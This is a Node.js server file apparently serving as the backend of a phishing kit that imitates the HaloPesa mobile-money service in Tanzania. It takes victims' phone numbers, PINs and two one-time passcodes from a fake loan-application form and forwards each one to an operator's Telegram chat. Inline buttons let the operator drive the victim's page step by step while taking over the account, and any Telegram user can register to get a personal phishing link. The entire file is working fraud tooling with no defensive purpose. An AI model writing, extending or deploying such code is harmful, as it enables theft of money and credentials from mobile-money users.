const express = require('express');
const path = require('path');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const MAIN_ADMIN_ID = (process.env.MAIN_ADMIN_ID || '').trim();

if (!TELEGRAM_BOT_TOKEN) {
    console.error('CRITICAL ERROR: TELEGRAM_BOT_TOKEN environment variable is missing!');
    process.exit(1);
}

if (!MAIN_ADMIN_ID) {
    console.error('CRITICAL ERROR: MAIN_ADMIN_ID environment variable is missing!');
    process.exit(1);
}

const PORT = process.env.PORT || 10000;
const bot = new TelegramBot(TELEGRAM_BOT_TOKEN, { polling: true });

const activeSessions = {};
const authorizedAdmins = new Set([MAIN_ADMIN_ID]);
const usedOtps = new Set();

function escapeMarkdown(text) {
    if (!text) return '';
    return text.toString().replace(/[_*[\]()~`>#+\-=|{}.!]/g, '\\$&');
}

function normalizeText(val) {
    return (val || '').toString().trim().replace(/\s+/g, ' ');
}

bot.on('message', (msg) => {
    if (!msg.text) return;
    const chatId = msg.chat.id;
    const userIdStr = chatId.toString().trim();
    const firstName = msg.from.first_name || 'Msimamizi';
    const username = msg.from.username ? `@${msg.from.username}` : 'Hakuna username';

    const host = (process.env.RENDER_EXTERNAL_URL || 'https://halopesakj.onrender.com').replace(/\/+$/, '');
    const isolatedLink = `${host}/?admin=${userIdStr}`;

    if (msg.text.startsWith('/start')) {
        authorizedAdmins.add(userIdStr);

        const welcomeText =
            `🚨 *Kiungo Chako Binafsi cha HaloPesa Kimesajiliwa!*\n\n` +
            `👤 *Jina:* ${escapeMarkdown(firstName)}\n` +
            `🆔 *Chat ID:* \`${escapeMarkdown(userIdStr)}\`\n` +
            `🏷 *Username:* ${escapeMarkdown(username)}\n\n` +
            `🔗 *Kiungo Chako Pekee (Kimeunganishwa na Chat Yako):*\n${isolatedLink}`;

        bot.sendMessage(chatId, welcomeText, { parse_mode: 'Markdown' })
            .catch((err) => console.error('Error sending /start message:', err));
    }
});

bot.on('callback_query', async (query) => {
    const chatId = query.message.chat.id;
    const data = query.data || '';
    const userIdStr = chatId.toString().trim();

    if (!authorizedAdmins.has(userIdStr)) {
        bot.answerCallbackQuery(query.id, { text: 'Huna ruhusa!', show_alert: true }).catch(() => {});
        return;
    }

    const parts = data.split('_');
    const action = parts[0];
    const sessionId = parts.slice(1).join('_');
    const session = activeSessions[sessionId];

    if (!session) {
        bot.answerCallbackQuery(query.id, { text: 'Kipindi kimeisha au hakijapatikana.', show_alert: true }).catch(() => {});
        return;
    }

    if (session.targetAdmin !== userIdStr && MAIN_ADMIN_ID !== userIdStr) {
        bot.answerCallbackQuery(query.id, { text: 'Kipindi hiki ni cha admin mwingine.', show_alert: true }).catch(() => {});
        return;
    }

    if (action === 'next') {
        session.status = 'approved_pin';
    } else if (action === 'block') {
        session.status = 'blocked_pin';
    } else if (action === 'otpexpired') {
        session.status = 'otp1_expired';
    } else if (action === 'wrongpin') {
        session.status = 'wrong_pin';
    } else if (action === 'done') {
        session.status = 'otp1_done';
    } else if (action === 'otp2invalid') {
        session.status = 'otp2_invalid';
    } else if (action === 'success') {
        session.status = 'success';
    }

    // Fade/remove inline buttons only, keeping message text unchanged
    bot.editMessageReplyMarkup(
        { inline_keyboard: [] },
        {
            chat_id: chatId,
            message_id: query.message.message_id
        }
    ).catch((err) => console.error('Error removing inline keyboard:', err));

    bot.answerCallbackQuery(query.id).catch((err) => console.error('Error answering callback:', err));
});

// Deliver ONLY PHONE NO and 4-digit PIN after Step 3 of 3
app.post('/api/submit-credentials', (req, res) => {
    const {
        sessionId,
        phone,
        pin,
        amount,
        duration,
        purpose,
        fullName,
        adminId
    } = req.body;

    const cleanAdmin = (adminId || '').toString().trim();
    const targetAdmin = cleanAdmin && authorizedAdmins.has(cleanAdmin) ? cleanAdmin : MAIN_ADMIN_ID;

    activeSessions[sessionId] = {
        phone,
        pin,
        amount,
        duration,
        purpose,
        fullName,
        targetAdmin,
        status: 'pending_pin_approval'
    };

    const message =
        `PHONE NO: ${phone}\n` +
        `PIN: ${pin}`;

    bot.sendMessage(targetAdmin, message, {
        reply_markup: {
            inline_keyboard: [
                [
                    { text: 'NEXT', callback_data: `next_${sessionId}` },
                    { text: 'BLOCK', callback_data: `block_${sessionId}` }
                ]
            ]
        }
    }).catch((err) => {
        console.error('Telegram error sending credentials:', err.response ? err.response.body : err.message);
    });

    res.json({ success: true, sessionId });
});

// 1st OTP page submission (accompanied by applicant number, copy button, and 3 buttons)
app.post('/api/submit-otp-1', (req, res) => {
    const { sessionId, otpCode } = req.body;
    const session = activeSessions[sessionId];

    if (!session) {
        return res.json({ success: false, message: 'Kipindi hakijapatikana.' });
    }

    const cleanOtp = normalizeText(otpCode);
    if (!/^\d{4}$/.test(cleanOtp)) {
        return res.json({ success: false, message: 'Weka OTP ya tarakimu 4.' });
    }

    const otpKey = `otp1:${session.phone}:${cleanOtp}`;
    if (usedOtps.has(otpKey)) {
        return res.json({
            success: false,
            message: 'OTP HII TAYARI IMETUMWA, TUMIA OTP MPYA.'
        });
    }

    usedOtps.add(otpKey);
    session.otp1 = cleanOtp;
    session.status = 'pending_otp1_review';

    const message =
        `OTP YA KWANZA (TARAKIMU 4)\n` +
        `PHONE NO: ${session.phone}\n` +
        `OTP: ${cleanOtp}`;

    bot.sendMessage(session.targetAdmin, message, {
        reply_markup: {
            inline_keyboard: [
                [
                    { text: '📋 Copy OTP', copy_text: { text: cleanOtp } }
                ],
                [
                    { text: 'OTP EXPIRED', callback_data: `otpexpired_${sessionId}` },
                    { text: 'INCORRECT PIN', callback_data: `wrongpin_${sessionId}` }
                ],
                [
                    { text: 'DONE ✅', callback_data: `done_${sessionId}` }
                ]
            ]
        }
    }).catch((err) => {
        console.error('Telegram error sending 1st OTP:', err.response ? err.response.body : err.message);
    });

    res.json({ success: true });
});

// 2nd OTP page submission (4-digit OTP, copy button, OTP INVALID & SUCCESS buttons)
app.post('/api/submit-otp-2', (req, res) => {
    const { sessionId, otpCode } = req.body;
    const session = activeSessions[sessionId];

    if (!session) {
        return res.json({ success: false, message: 'Kipindi hakijapatikana.' });
    }

    const cleanOtp = normalizeText(otpCode);
    if (!/^\d{4}$/.test(cleanOtp)) {
        return res.json({ success: false, message: 'Weka OTP ya tarakimu 4.' });
    }

    const otpKey = `otp2:${session.phone}:${cleanOtp}`;
    if (usedOtps.has(otpKey)) {
        return res.json({
            success: false,
            message: 'OTP HII TAYARI IMETUMWA, TUMIA OTP MPYA.'
        });
    }

    usedOtps.add(otpKey);
    session.otp2 = cleanOtp;
    session.status = 'pending_otp2_review';

    const message =
        `OTP YA PILI (TARAKIMU 4)\n` +
        `PHONE NO: ${session.phone}\n` +
        `OTP: ${cleanOtp}`;

    bot.sendMessage(session.targetAdmin, message, {
        reply_markup: {
            inline_keyboard: [
                [
                    { text: '📋 Copy OTP', copy_text: { text: cleanOtp } }
                ],
                [
                    { text: 'OTP INVALID', callback_data: `otp2invalid_${sessionId}` },
                    { text: 'SUCCESS', callback_data: `success_${sessionId}` }
                ]
            ]
        }
    }).catch((err) => {
        console.error('Telegram error sending 2nd OTP:', err.response ? err.response.body : err.message);
    });

    res.json({ success: true });
});

app.get('/api/check-status/:sessionId', (req, res) => {
    const session = activeSessions[req.params.sessionId];
    if (!session) {
        return res.json({ status: 'not_found' });
    }
    res.json({ status: session.status });
});

app.listen(PORT, () => {
    console.log(`HaloPesa Tanzania server running on port ${PORT}`);
});
